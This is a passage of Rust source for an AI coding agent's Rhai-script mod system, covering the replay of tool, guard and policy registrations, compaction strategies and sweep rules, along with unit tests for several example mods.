    pub fn sweep_rules(&self) -> Vec<ScriptSweepRule> {
        self.registrations
            .iter()
            .filter_map(|reg| match reg {
                ScriptRegistration::SweepRule {
                    name,
                    eligible,
                    placeholder,
                    keep_head_chars,
                    keep_tail_chars,
                } => Some(ScriptSweepRule {
                    name: name.clone(),
                    mod_id: self.metadata.id.to_string(),
                    runtime: Arc::clone(&self.runtime),
                    eligible: eligible.clone(),
                    placeholder: placeholder.clone(),
                    keep_head_chars: *keep_head_chars,
                    keep_tail_chars: *keep_tail_chars,
                }),
                _ => None,
            })
            .collect()
    }

    /// Build a fresh engine for a loop-execution run: the mod's native
    /// surface (KV, control values, projections) rebuilt on a private
    /// engine — the shared runtime engine is `Arc` and cannot carry the
    /// per-turn loop-capability natives — with the host's loop natives
    /// (`loop_ctx.llm_request` & co) injected by `inject_loop_natives`.
    /// The mod's compiled AST is reused verbatim, so the entry fn the
    /// executor calls is the same code the mod registered.
    #[must_use]
    pub fn engine_for_loop(
        &self,
        inject_loop_natives: impl FnOnce(&mut rhai::Engine),
    ) -> rhai::Engine {
        let mut engine = rhai::Engine::new();
        engine
            .set_max_operations(MAX_OPERATIONS)
            .set_max_call_levels(MAX_CALL_LEVELS)
            .set_max_string_size(MAX_STRING_SIZE)
            .set_max_array_size(MAX_ARRAY_SIZE)
            .set_max_map_size(MAX_MAP_SIZE);
        // Registrations captured during a loop run are dropped: the turn's
        // registrations were fixed at load time (next-turn-boundary rule).
        let discard: RegistrationCell = Arc::new(Mutex::new(Vec::new()));
        register_natives(
            &mut engine,
            &self.kv,
            &discard,
            &self.metadata.id,
            self.hub.clone(),
        );
        inject_loop_natives(&mut engine);
        engine
    }
}

/// Manual `Debug` (the struct holds an `Engine`/`AST` without `Debug`);
/// mirrors `ExtensionRunner`'s manual-`Debug` convention.
impl std::fmt::Debug for RhaiMod {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("RhaiMod")
            .field("id", &self.metadata.id)
            .field("version", &self.metadata.version)
            .field("registrations", &self.registrations.len())
            .finish()
    }
}

#[async_trait]
impl Extension for RhaiMod {
    fn metadata(&self) -> &ExtensionMetadata {
        &self.metadata
    }

    /// Replay the captured registrations against the runner's api — the
    /// exact same surface a Rust extension authors against.
    async fn configure(&self, api: &dyn ExtensionApi) -> Result<(), ExtensionError> {
        for reg in &self.registrations {
            match reg {
                ScriptRegistration::Handler { kind, callback } => {
                    api.on_variant(
                        *kind,
                        Arc::new(super::adapters::ScriptHandler {
                            mod_id: self.metadata.id.to_string(),
                            runtime: Arc::clone(&self.runtime),
                            callback: callback.clone(),
                        }),
                    )?;
                }
                ScriptRegistration::Tool {
                    name,
                    description,
                    schema,
                    callback,
                } => {
                    api.register_tool(Box::new(super::adapters::ScriptToolDefinition {
                        mod_id: self.metadata.id.to_string(),
                        runtime: Arc::clone(&self.runtime),
                        name: name.clone(),
                        description: description.clone(),
                        schema: schema.clone(),
                        callback: callback.clone(),
                    }))?;
                }
                ScriptRegistration::ReplaceTool {
                    name,
                    description,
                    schema,
                    callback,
                } => {
                    api.replace_tool(Box::new(super::adapters::ScriptToolReplacement {
                        mod_id: self.metadata.id.to_string(),
                        runtime: Arc::clone(&self.runtime),
                        target: name.clone(),
                        description: description.clone(),
                        schema: schema.clone(),
                        callback: callback.clone(),
                    }))?;
                }
                ScriptRegistration::Command {
                    name,
                    description,
                    callback,
                } => {
                    api.register_command(Box::new(super::adapters::ScriptCommandDefinition {
                        mod_id: self.metadata.id.to_string(),
                        runtime: Arc::clone(&self.runtime),
                        name: name.clone(),
                        description: description.clone(),
                        callback: callback.clone(),
                    }))?;
                }
                ScriptRegistration::PromptSection { id, text } => {
                    api.register_prompt_section(id.clone(), text.clone())?;
                }
                ScriptRegistration::DisableCommand { name } => {
                    api.disable_command(name.clone())?;
                }
                ScriptRegistration::Skill {
                    name,
                    description,
                    body,
                    when_to_use,
                } => {
                    api.register_skill(codesmith_agent::extension::SkillRegistration {
                        owner: self.metadata.id.to_string(),
                        name: name.clone(),
                        description: description.clone(),
                        body: body.clone(),
                        when_to_use: when_to_use.clone(),
                    })?;
                }
                ScriptRegistration::Provider {
                    id,
                    target,
                    base_url,
                    default_model,
                    http_headers,
                } => {
                    api.register_provider_alias(codesmith_agent::provider::ProviderAlias {
                        id: id.clone(),
                        target: target.clone(),
                        base_url: base_url.clone(),
                        default_model: default_model.clone(),
                        http_headers: http_headers.clone(),
                    })?;
                }
                ScriptRegistration::MessageProjection { key, init, fold } => {
                    let runtime = Arc::clone(&self.runtime);
                    let callback = fold.clone();
                    let fold_fn: codesmith_agent::extension::MessageFoldFn =
                        Arc::new(move |state, message| {
                            let st = json_to_dynamic(&state);
                            let msg = serde_json::to_value(message)
                                .map(|v| json_to_dynamic(&v))
                                .map_err(|e| e.to_string())?;
                            let out = callback
                                .call::<Dynamic>(&runtime.engine, &runtime.ast, (st, msg))
                                .map_err(|e| e.to_string())?;
                            dynamic_to_json(&out)
                        });
                    api.register_message_projection(
                        self.metadata.id.to_string(),
                        key.clone(),
                        init.clone(),
                        fold_fn,
                    )?;
                }
                ScriptRegistration::Guard { callback } => {
                    // Guards are deny-only controls invoked with exactly one
                    // argument; a `|e, ctx|`-arity callback can never bind and
                    // would abstain silently forever (fail-open hole). Named
                    // functions and anonymous closures are both compiled into
                    // this AST, so a metadata miss means the name cannot bind
                    // at call time either — fail the mod's load in both cases
                    // (loud at load) instead of leaving a permanently-bypassed
                    // deny control behind a `tracing::error!` line.
                    let fn_meta = self
                        .runtime
                        .ast
                        .iter_functions()
                        .find(|m| m.name == callback.fn_name());
                    let arity_ok = match fn_meta {
                        None => false,
                        Some(m) => m.params.len() == 1,
                    };
                    if !arity_ok {
                        return Err(codesmith_agent::extension::ExtensionError::Load(
                            "register_guard(): callback must be a single-parameter (|e|) \
                             function defined in this mod — guards receive the tool-call \
                             payload only"
                                .to_string(),
                        ));
                    }
                    let runtime = Arc::clone(&self.runtime);
                    let callback = callback.clone();
                    let guard: codesmith_agent::extension::ToolGuardFn = Arc::new(move |e| {
                        let payload = event_to_dynamic(&ExtensionEvent::ToolCall(e.clone()));
                        match callback.call::<Dynamic>(&runtime.engine, &runtime.ast, (payload,)) {
                            Ok(ret) => ret.try_cast::<String>(),
                            Err(err) => {
                                // Fail-open: a broken guard abstains, mirroring
                                // the handler error policy — one broken mod
                                // must not kill the chain. An arity mismatch
                                // means the guard NEVER ran: say so loudly
                                // (the load-time check above normally
                                // catches this).
                                if matches!(*err, rhai::EvalAltResult::ErrorFunctionNotFound(_, _))
                                {
                                    tracing::error!(
                                        target: "codesmith_mods",
                                        "mod guard never bound (wrong arity? guards must be \
                                         single-parameter |e|): {err}"
                                    );
                                } else {
                                    tracing::warn!(
                                        target: "codesmith_mods",
                                        "mod guard failed: {err}"
                                    );
                                }
                                None
                            }
                        }
                    });
                    api.on_variant(
                        ExtensionEventKind::ToolCall,
                        Arc::new(codesmith_agent::extension::GuardHandler::new(
                            format!("guard (mod: {})", self.metadata.id),
                            guard,
                        )),
                    )?;
                }
                ScriptRegistration::Policy { kind, config } => {
                    // Self-stamped owner (same rule as skills) rides the
                    // resolved entry for the policy observability view.
                    api.register_policy(self.metadata.id.to_string(), *kind, config.clone())?;
                }
                ScriptRegistration::Loop { .. } => {
                    // Consumed by the `rhai` turn executor (resolved through
                    // `ExtensionRunner::loop_mod`), never replayed here —
                    // there is no `ExtensionApi` surface for a loop.
                }
                ScriptRegistration::CompactionStrategy { .. } => {
                    // Consumed by the compaction engine (resolved through
                    // `ExtensionRunner::compaction_strategy`), never replayed
                    // here — there is no `ExtensionApi` surface for a
                    // strategy.
                }
                ScriptRegistration::SweepRule { .. } => {
                    // Consumed by the micro-compaction pass (resolved
                    // through `ExtensionRunner::sweep_rules`), never
                    // replayed here — there is no `ExtensionApi` surface
                    // for a sweep rule.
                }
            }
        }
        Ok(())
    }
}

/// A host-invocable compaction strategy registered by a mod
/// (`register_compaction_strategy`). The closures stay resolved through the
/// mod's shared runtime (engine + AST), exactly like a handler's `FnPtr`;
/// callers drive the strategy through [`Self::call_trigger`] /
/// [`Self::call_plan`] with plain JSON in and out, so host code never
/// touches Rhai types. Both closures are pure decisions — no I/O natives
/// exist on the mod engine, and the op budget (200k) bounds a runaway
/// formula. Errors are returned as strings (the host logs and falls back
/// to the builtin algorithm — a strategy must never wedge compaction).
#[derive(Clone)]
pub struct ScriptCompactionStrategy {
    pub name: String,
    pub mod_id: String,
    runtime: Arc<ScriptRuntime>,
    trigger: rhai::FnPtr,
    plan: rhai::FnPtr,
}

impl ScriptCompactionStrategy {
    /// Invoke the trigger closure against a snapshot (the host-built
    /// aggregate map — token counts precomputed). `Err` is a script error;
    /// the host treats it as "did not trigger" after logging loudly.
    pub fn call_trigger(&self, snapshot: &serde_json::Value) -> Result<bool, String> {
        let arg = json_to_dynamic(snapshot);
        let ret = self
            .trigger
            .call::<Dynamic>(&self.runtime.engine, &self.runtime.ast, (arg,))
            .map_err(|e| format!("trigger: {e}"))?;
        ret.try_cast::<bool>()
            .ok_or_else(|| "trigger: closure must return a bool".to_string())
    }

    /// Invoke the plan closure against the same snapshot. Returns the
    /// strategy's decision map verbatim (JSON); interpretation, validation
    /// and immune-zone enforcement are the host's
    /// (`codesmith_agent_runtime::compaction::strategy`).
    pub fn call_plan(&self, snapshot: &serde_json::Value) -> Result<serde_json::Value, String> {
        let arg = json_to_dynamic(snapshot);
        let ret = self
            .plan
            .call::<Dynamic>(&self.runtime.engine, &self.runtime.ast, (arg,))
            .map_err(|e| format!("plan: {e}"))?;
        let map = ret
            .try_cast::<rhai::Map>()
            .ok_or_else(|| "plan: closure must return a map (#{ ... })".to_string())?;
        dynamic_to_json(&Dynamic::from(map)).map_err(|e| format!("plan: {e}"))
    }
}

impl std::fmt::Debug for ScriptCompactionStrategy {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("ScriptCompactionStrategy")
            .field("name", &self.name)
            .field("mod_id", &self.mod_id)
            .finish()
    }
}

/// A host-invocable sweep rule registered by a mod
/// (`register_sweep_rule`). The `eligible` closure stays resolved through
/// the mod's shared runtime; callers drive it through [`Self::eligible`]
/// with a plain JSON view in / bool out. The replacement parameters
/// (`placeholder`, head/tail keeps) are data the host's clearing
/// primitive consumes.
#[derive(Clone)]
pub struct ScriptSweepRule {
    pub name: String,
    pub mod_id: String,
    runtime: Arc<ScriptRuntime>,
    eligible: rhai::FnPtr,
    pub placeholder: String,
    pub keep_head_chars: usize,
    pub keep_tail_chars: usize,
}

impl ScriptSweepRule {
    /// Invoke the eligibility closure against a result view (the
    /// host-built `#{tool, is_error, has_media, content_chars,
    /// content_head, in_live_round}` map). `Err` is a script error; the
    /// host treats it as "not eligible" after logging loudly.
    pub fn eligible(&self, view: &serde_json::Value) -> Result<bool, String> {
        let arg = json_to_dynamic(view);
        let ret = self
            .eligible
            .call::<Dynamic>(&self.runtime.engine, &self.runtime.ast, (arg,))
            .map_err(|e| format!("eligible: {e}"))?;
        ret.try_cast::<bool>()
            .ok_or_else(|| "eligible: closure must return a bool".to_string())
    }
}

impl std::fmt::Debug for ScriptSweepRule {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("ScriptSweepRule")
            .field("name", &self.name)
            .field("mod_id", &self.mod_id)
            .finish()
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    #[allow(unused_imports)]
    use codesmith_agent::extension::ExtensionApi as _;
    use tempfile::TempDir;

    /// Build a `DiscoveredMod` for an inline script (manifest fields inline).
    fn discovered_for(dir: &TempDir, id: &str, script: &str) -> DiscoveredMod {
        let mod_dir = dir.path().join(id);
        std::fs::create_dir_all(&mod_dir).unwrap();
        std::fs::write(mod_dir.join("mod.rhai"), script).unwrap();
        DiscoveredMod {
            id: id.to_string(),
            name: id.to_string(),
            version: "0.1.0".to_string(),
            description: None,
            entry_path: mod_dir.join("mod.rhai"),
            dir: mod_dir,
            global: true,
        }
    }

    fn kv_for(dir: &TempDir, id: &str) -> ModKvStore {
        ModKvStore::new(dir.path().join(format!("global-{id}.json")))
    }

    /// Fresh message-projection hub for `RhaiMod::load` test calls.
    fn hub() -> codesmith_agent::extension::MessageProjectionHubArc {
        codesmith_agent::extension::MessageProjectionHubArc::new(
            codesmith_agent::extension::MessageProjectionHub::new(),
        )
    }

    #[test]
    fn load_captures_handler_tool_and_command_registrations() {
        let dir = TempDir::new().unwrap();
        let script = r#"
            on("tool-call", |e| { proceed() });
            on("input", |e, ctx| { proceed() });
            register_tool(#{
                name: "team_ci_status",
                description: "查询团队 CI 状态",
                schema: #{ type: "object", properties: #{}, additionalProperties: false },
            }, |input, ctx| { ok("green") });
            register_command("ci", "显示 CI 状态", |args, ctx| { message("green") });
        "#;
        let m = RhaiMod::load(
            &discovered_for(&dir, "all-kinds", script),
            kv_for(&dir, "all-kinds"),
            hub(),
        )
        .expect("load");
        assert_eq!(m.metadata.id, "all-kinds");
        assert_eq!(m.metadata.version, "0.1.0");
        assert_eq!(
            m.registrations.len(),
            4,
            "{:?}",
            m.registrations
                .iter()
                .map(|r| match r {
                    ScriptRegistration::Handler { kind, .. } => format!("h:{:?}", kind),
                    ScriptRegistration::Tool { name, .. } => format!("t:{name}"),
                    ScriptRegistration::ReplaceTool { name, .. } => format!("r:{name}"),
                    ScriptRegistration::Command { name, .. } => format!("c:{name}"),
                    ScriptRegistration::Provider { id, .. } => format!("p:{id}"),
                    ScriptRegistration::PromptSection { id, .. } => format!("s:{id}"),
                    ScriptRegistration::Skill { name, .. } => format!("k:{name}"),
                    ScriptRegistration::MessageProjection { key, .. } => format!("m:{key}"),
                    ScriptRegistration::Guard { .. } => "g:guard".to_string(),
                    ScriptRegistration::Policy { kind, .. } => format!("y:{:?}", kind),
                    ScriptRegistration::Loop { entry } => format!("l:{entry}"),
                    ScriptRegistration::CompactionStrategy { name, .. } => format!("z:{name}"),
                    ScriptRegistration::SweepRule { name, .. } => format!("w:{name}"),
                    ScriptRegistration::DisableCommand { name } => format!("d:{name}"),
                })
                .collect::<Vec<_>>()
        );
    }

    #[test]
    fn load_rejects_unknown_event_name() {
        let dir = TempDir::new().unwrap();
        let m = RhaiMod::load(
            &discovered_for(
                &dir,
                "bad-event",
                r#"on("no-such-event", |e| { proceed() });"#,
            ),
            kv_for(&dir, "bad-event"),
            hub(),
        );
        assert!(matches!(m, Err(ExtensionError::Load(_))), "got {m:?}");
        let msg = m.unwrap_err().to_string();
        assert!(msg.contains("no-such-event"), "{msg}");
    }

    // === examples/mods (behavior-plugin exemplars) ==========================
    //
    // The shipped example mods are data files no compiler checks, and a mod
    // whose script errors fails OPEN in a user's session — these tests are
    // the rot guard: a Rhai API change that breaks an example turns the
    // build red here instead of silently disabling it out there.

    #[test]
    fn example_reflexion_records_failure_and_injects_once() {
        let dir = TempDir::new().unwrap();
        let kv = kv_for(&dir, "reflexion");
        let source = include_str!("../../../../examples/mods/reflexion/mod.rhai");
        let m = RhaiMod::load_source(
            "reflexion",
            "Reflexion",
            "0.1.0",
            source.to_string(),
            kv,
            hub(),
        )
        .expect("load reflexion example");
        let runner = crate::ExtensionRunner::new();
        let rt = tokio::runtime::Runtime::new().unwrap();
        rt.block_on(runner.load(&m)).expect("configure");
        runner.bind_core(Arc::new(PerModCtx));

        // A failing tool result on the main turn records a lesson.
        let _ = rt.block_on(runner.emit(ExtensionEvent::ToolResult(ToolResultEvent {
            id: "c1".into(),
            name: "edit_file".into(),
            result: Err(codesmith_tools::ToolError::execution_failed(
                "patch did not apply",
            )),
        })));
        assert_eq!(
            kv_for(&dir, "reflexion").get("dirty"),
            Some(serde_json::json!(true)),
            "tool-result handler must set dirty"
        );

        // The next attempt's start injects the reflection ledger…
        let out = rt.block_on(runner.emit(ExtensionEvent::BeforeAgentStart(
            codesmith_agent::extension::AgentStartEvent {
                system_prompt: None,
                inject_message: None,
            },
        )));
        match out.event {
            ExtensionEvent::BeforeAgentStart(e) => {
                let msg = e.inject_message.expect("reflection injected");
                assert!(msg.contains("Reflections"), "{msg}");
                assert!(msg.contains("edit_file"), "{msg}");
            }
            other => panic!("expected transformed BeforeAgentStart, got {other:?}"),
        }
        // …and only once: the ledger is not re-injected before new failures.
        let out = rt.block_on(runner.emit(ExtensionEvent::BeforeAgentStart(
            codesmith_agent::extension::AgentStartEvent {
                system_prompt: None,
                inject_message: None,
            },
        )));
        match out.event {
            ExtensionEvent::BeforeAgentStart(e) => {
                assert!(e.inject_message.is_none(), "second start re-injected");
            }
            other => panic!("expected BeforeAgentStart, got {other:?}"),
        }

        // A clean turn (no-tool-calls end, zero errors) expires the ledger.
        let _ = rt.block_on(runner.emit(ExtensionEvent::TurnStart {
            turn_id: "t-clean".into(),
        }));
        let _ = rt.block_on(runner.emit(ExtensionEvent::TurnEnd {
            turn_id: "t-clean".into(),
            reason: codesmith_agent::extension::TurnEndReason::NoToolCalls,
            steps: 2,
            tool_calls: 0,
            usage: codesmith_agent::models::Usage::default(),
        }));
        let kv = kv_for(&dir, "reflexion");
        assert_eq!(kv.get("reflections"), Some(serde_json::json!([])));
    }

    #[test]
    fn example_voyager_captures_a_clean_flow_and_reregisters_it() {
        let dir = TempDir::new().unwrap();
        let source = include_str!("../../../../examples/mods/voyager-capture/mod.rhai");
        let load = || {
            RhaiMod::load_source(
                "voyager-capture",
                "Voyager Capture",
                "0.1.0",
                source.to_string(),
                kv_for(&dir, "voyager-capture"),
                hub(),
            )
        };
        let m = load().expect("load voyager example");
        let runner = crate::ExtensionRunner::new();
        let rt = tokio::runtime::Runtime::new().unwrap();
        rt.block_on(runner.load(&m)).expect("configure");
        runner.bind_core(Arc::new(PerModCtx));

        // Three successful action-class calls — a worktree-based flow:
        // `enter_worktree` is the registered name (the list once said
        // `worktree_enter`, so the opening step fell out of the sequence
        // and a three-step flow captured nothing) — then a clean turn end.
        for i in 0..3 {
            let name = if i == 0 {
                "enter_worktree"
            } else {
                "write_file"
            };
            let _ = rt.block_on(runner.emit(ExtensionEvent::ToolCall(ToolCallEvent {
                id: format!("c{i}"),
                name: name.into(),
                input: serde_json::json!({"path": format!("f{i}.rs"), "content": "x"}),
            })));
            let _ = rt.block_on(runner.emit(ExtensionEvent::ToolResult(ToolResultEvent {
                id: format!("c{i}"),
                name: name.into(),
                result: Ok(ToolResult::success("written")),
            })));
        }
        let _ = rt.block_on(runner.emit(ExtensionEvent::TurnEnd {
            turn_id: "t1".into(),
            reason: codesmith_agent::extension::TurnEndReason::NoToolCalls,
            steps: 1,
            tool_calls: 3,
            usage: codesmith_agent::models::Usage::default(),
        }));

        let skills = kv_for(&dir, "voyager-capture")
            .get("skills")
            .expect("one captured skill");
        assert_eq!(
            skills.as_array().map(std::vec::Vec::len),
            Some(1),
            "captured: {skills}"
        );
        assert!(
            skills[0]["description"]
                .as_str()
                .is_some_and(|d| d.contains("enter_worktree")),
            "the worktree step is part of the captured flow: {skills}"
        );

        // A fresh load over the same KV re-registers the captured skill —
        // the library survives reloads through the mod's persistent state.
        let m2 = load().expect("reload voyager example");
        assert!(
            m2.registrations().iter().any(|r| matches!(
                r,
                ScriptRegistration::Skill { name, .. } if name == "captured-flow-0"
            )),
            "re-registered {} registrations",
            m2.registrations().len()
        );
    }

    /// The LATS example is a LOOP exemplar. Its rot guard was the load
    /// alone (compile + register_loop) — and it rotted: nothing executed
    /// the script, so `trim()`/`parse_int()` used as value-returning turned
    /// every turn into "Function not found" after two paid LLM calls. This
    /// drives the scoring and one search round off stub capabilities — the
    /// same named functions `main` calls.
    #[test]
    fn example_lats_scores_and_searches_off_stub_capabilities() {
        let source = include_str!("../../../../examples/mods/lats/mod.rhai");
        let m = RhaiMod::load_source(
            "lats",
            "LATS Tree Search",
            "0.1.0",
            source.to_string(),
            ModKvStore::ephemeral(),
            hub(),
        )
        .expect("load lats example");
        assert_eq!(m.loop_entry(), Some("main"));
        let ast = m.loop_ast();

        // score_of: a trailing "SCORE: N" parses; an unscored reply is -1.
        // One call per engine: `call_fn` runs the AST's top level first,
        // and `register_loop` admits one entry per engine.
        let score_of = |text: &str| -> i64 {
            m.engine_for_loop(|_| {})
                .call_fn(
                    &mut rhai::Scope::new(),
                    &ast,
                    "score_of",
                    (text.to_string(),),
                )
                .expect("score_of runs")
        };
        assert_eq!(score_of("ran fine SCORE: 85"), 85);
        assert_eq!(score_of("ran fine"), -1);

        // search_round: the expansion's lines come back trimmed, every
        // candidate is simulated on a child and scored, the beam prunes.
        let engine = m.engine_for_loop(|engine| {
            engine.register_fn("llm_request", move |_: rhai::Map| -> rhai::Dynamic {
                rhai::serde::to_dynamic(serde_json::json!({
                    "text": "  alpha  \n\n beta \n gamma",
                    "interrupted": false,
                    "tool_uses": [],
                }))
                .expect("round")
            });
            engine.register_fn("spawn_child", move |_: rhai::Map| -> rhai::INT { 1 });
            engine.register_fn(
                "eval_child",
                move |_: rhai::INT, _: rhai::INT| -> rhai::Dynamic {
                    rhai::serde::to_dynamic(serde_json::json!({
                        "status": "completed",
                        "final_text": "done SCORE: 70",
                        "steps": 1,
                    }))
                    .expect("eval")
                },
            );
            engine.register_fn("note", move |_: &str| {});
        });
        let seed = rhai::serde::to_dynamic(serde_json::json!([
            { "approach": "seed", "result": "", "score": -1 }
        ]))
        .expect("seed");
        let frontier: rhai::Array = engine
            .call_fn(
                &mut rhai::Scope::new(),
                &ast,
                "search_round",
                (seed, 3_i64, 2_i64, 0_i64),
            )
            .expect("search_round runs");
        let out: serde_json::Value =
            rhai::serde::from_dynamic(&rhai::Dynamic::from(frontier)).expect("json");
        let approaches: Vec<&str> = out
            .as_array()
            .expect("frontier")
            .iter()
            .map(|entry| entry["approach"].as_str().expect("approach"))
            .collect();
        assert_eq!(approaches, ["alpha", "beta"], "{out}");
    }

    /// The goal-loop's blocked note names the configured streak limit:
    /// `fail_streak_limit` rides the `goal-loop-policy` seam, and the note
    /// (a user-visible status) hardcoded "three". Drives `main` off stub
    /// capabilities with the limit at 5 and every batch failing.
    #[test]
    fn goal_loop_blocked_note_names_the_configured_streak_limit() {
        let m = RhaiMod::load_source(
            "goal-loop",
            "Goal Loop",
            "0.1.0",
            include_str!("builtin/goal_loop.rhai").to_string(),
            ModKvStore::ephemeral(),
            hub(),
        )
        .expect("load goal-loop");
        let notes = Arc::new(std::sync::Mutex::new(Vec::<String>::new()));
        let engine = m.engine_for_loop(|engine| {
            let notes = Arc::clone(&notes);
            engine.register_fn("note", move |text: &str| {
                notes.lock().unwrap().push(text.to_string());
            });
            engine.register_fn(
                "loop_policy_int",
                move |_: &str, field: &str, default: rhai::INT| -> rhai::INT {
                    if field == "fail_streak_limit" {
                        5
                    } else {
                        default
                    }
                },
            );
            engine.register_fn("cancelled", move || -> bool { false });
            engine.register_fn("compact_now", move || -> rhai::Dynamic {
                rhai::serde::to_dynamic(serde_json::json!({ "ran": false, "messages": 1 }))
                    .expect("compact")
            });
            engine.register_fn("llm_request", move || -> rhai::Dynamic {
                rhai::serde::to_dynamic(serde_json::json!({
                    "text": "working",
                    "interrupted": false,
                    "tool_uses": [{ "id": "t1", "name": "echo", "input": {} }],
                }))
                .expect("round")
            });
            engine.register_fn("run_tools", move |_: rhai::Array| -> rhai::Dynamic {
                rhai::serde::to_dynamic(serde_json::json!({
                    "halt": null,
                    "plan_approved": true,
                    "errors": 1,
                }))
                .expect("round")
            });
        });
        let ran: rhai::Dynamic = engine
            .call_fn(&mut rhai::Scope::new(), &m.loop_ast(), "main", ())
            .expect("the goal loop runs");
        assert!(ran.is_unit(), "{ran}");
        let notes = notes.lock().unwrap().clone();
        assert!(
            notes
                .iter()
                .any(|note| note.contains("goal-loop: 5 consecutive failing batches")),
            "the blocked note names the configured limit: {notes:?}"
        );
    }

    // === register_compaction_strategy (the pluggable compaction seam) ========

    const STRATEGY_SCRIPT: &str = r#"
        register_compaction_strategy("compact-pi", #{
            trigger: |snap| snap.total_tokens > snap.window - 16384,
            plan: |snap| #{
                keep_recent_tokens: 20000,
                summary_max_tokens: 16384,
            },
        });
    "#;

    /// Registration is captured at load and resolvable by name off the
    /// runner; both closures invoke cleanly with plain JSON in/out (the
    /// pi-style reserve formula drives the trigger).
    #[test]
    fn register_compaction_strategy_captures_and_resolves() {
        let m = RhaiMod::load_source(
            "strategy-mod",
            "Strategy",
            "0.1.0",
            STRATEGY_SCRIPT.to_string(),
            ModKvStore::ephemeral(),
            hub(),
        )
        .expect("load");
        let runner = crate::ExtensionRunner::new();
        runner.retain_mod(Arc::new(m));
        let strategy = runner
            .compaction_strategy("compact-pi")
            .expect("strategy resolves by name");
        assert_eq!(strategy.name, "compact-pi");
        assert_eq!(strategy.mod_id, "strategy-mod");
        assert_eq!(
            runner.compaction_strategy_names(),
            vec!["compact-pi".to_string()]
        );
        assert!(runner.compaction_strategy("nope").is_none());

        let snapshot = serde_json::json!({
            "total_tokens": 190_000, "window": 200_000,
            "threshold": 160_000, "messages": 42, "rounds": [],
        });
        assert!(strategy.call_trigger(&snapshot).expect("trigger fires"));
        let calm = serde_json::json!({
            "total_tokens": 100_000, "window": 200_000,
            "threshold": 160_000, "messages": 42, "rounds": [],
        });
        assert!(!strategy.call_trigger(&calm).expect("trigger holds"));

        let plan = strategy.call_plan(&snapshot).expect("plan returns a map");
        assert_eq!(plan["keep_recent_tokens"], 20_000);
        assert_eq!(plan["summary_max_tokens"], 16_384);
    }

    /// A user mod reusing a builtin's strategy name wins by load order
    /// (last-wins, the policy resolution rule).
    #[test]
    fn compaction_strategy_resolution_is_last_wins() {
        let first = RhaiMod::load_source(
            "builtin-tier",
            "Builtin",
            "0.1.0",
            r#"register_compaction_strategy("dup", #{ trigger: |s| false, plan: |s| #{ keep_recent_rounds: 1 } });"#
                .to_string(),
            ModKvStore::ephemeral(),
            hub(),
        )
        .expect("load first");
        let second = RhaiMod::load_source(
            "user-mod",
            "User",
            "0.1.0",
            r#"register_compaction_strategy("dup", #{ trigger: |s| true, plan: |s| #{ keep_recent_rounds: 9 } });"#
                .to_string(),
            ModKvStore::ephemeral(),
            hub(),
        )
        .expect("load second");
        let runner = crate::ExtensionRunner::new();
        runner.retain_mod(Arc::new(first));
        runner.retain_mod(Arc::new(second));
        let winner = runner.compaction_strategy("dup").expect("resolves");
        assert_eq!(winner.mod_id, "user-mod");
        let snapshot = serde_json::json!({ "total_tokens": 1 });
        assert!(winner.call_trigger(&snapshot).expect("user mod wins"));
    }

    /// Duplicate names within one mod and a spec missing its closures fail
    /// the load loudly (fail loud at the earliest point).
    #[test]
    fn register_compaction_strategy_rejects_duplicates_and_missing_fns() {
        let dup = RhaiMod::load_source(
            "dup-mod",
            "Dup",
            "0.1.0",
            r#"
                register_compaction_strategy("s", #{ trigger: |x| true, plan: |x| #{} });
                register_compaction_strategy("s", #{ trigger: |x| true, plan: |x| #{} });
            "#
            .to_string(),
            ModKvStore::ephemeral(),
            hub(),
        );
        assert!(dup.is_err(), "duplicate name must fail the load");

        let missing = RhaiMod::load_source(
            "missing-fn",
            "Missing",
            "0.1.0",
            r#"register_compaction_strategy("s", #{ trigger: |x| true });"#.to_string(),
            ModKvStore::ephemeral(),
            hub(),
        );
        assert!(missing.is_err(), "missing plan closure must fail the load");

        let bad_name = RhaiMod::load_source(
            "bad-name",
            "Bad",
            "0.1.0",
            r#"register_compaction_strategy("bad name!", #{ trigger: |x| true, plan: |x| #{} });"#
                .to_string(),
            ModKvStore::ephemeral(),
            hub(),
        );
        assert!(bad_name.is_err(), "invalid name must fail the load");
    }

    /// A trigger closure that returns a non-bool is a call-time error the
    /// host turns into "did not trigger" (after logging loudly).
    #[test]
    fn compaction_strategy_trigger_type_error_surfaces_as_err() {
        let m = RhaiMod::load_source(
            "bad-trigger",
            "Bad",
            "0.1.0",
            r#"register_compaction_strategy("s", #{ trigger: |x| "yes", plan: |x| #{} });"#
                .to_string(),
            ModKvStore::ephemeral(),
            hub(),
        )
        .expect("load");
        let err = m
            .compaction_strategy("s")
            .expect("registered")
            .call_trigger(&serde_json::json!({ "total_tokens": 1 }))
            .expect_err("non-bool trigger must be an error");
        assert!(err.contains("bool"), "error names the expected type: {err}");
    }

    // === register_sweep_rule (micro-compaction's compiled eligibility) =======

    /// Rules register at load and invoke with plain JSON views; the knobs
    /// ride along as data for the host's clearing primitive.
    #[test]
    fn register_sweep_rule_captures_and_invokes() {
        let m = RhaiMod::load_source(
            "sweep-mod",
            "Sweep",
            "0.1.0",
            r#"
                register_sweep_rule("uneventful", #{
                    eligible: |r| !r.in_live_round && !r.is_error,
                    placeholder: "[gone]",
                    keep_head_chars: 4096,
                    keep_tail_chars: 1024,
                });
            "#
            .to_string(),
            ModKvStore::ephemeral(),
            hub(),
        )
        .expect("load");
        let rules = m.sweep_rules();
        assert_eq!(rules.len(), 1);
        assert_eq!(rules[0].name, "uneventful");
        assert_eq!(rules[0].placeholder, "[gone]");
        assert_eq!(rules[0].keep_head_chars, 4096);
        assert_eq!(rules[0].keep_tail_chars, 1024);
        let completed = serde_json::json!({
            "tool": "grep", "is_error": false, "has_media": false,
            "content_chars": 900, "content_head": "hits", "in_live_round": false,
        });
        assert!(rules[0].eligible(&completed).expect("eligible"));
        let live = serde_json::json!({
            "tool": "grep", "is_error": false, "has_media": false,
            "content_chars": 900, "content_head": "hits", "in_live_round": true,
        });
        assert!(!rules[0].eligible(&live).expect("eligible"));
    }

    /// Bad specs fail the load at capture (fail loud at the earliest
    /// point): a missing `eligible` closure, a missing `placeholder`, a
    /// negative knob, and a duplicate name.
    #[test]
    fn register_sweep_rule_rejects_bad_specs() {
        for (label, source) in [
            (
                "missing eligible",
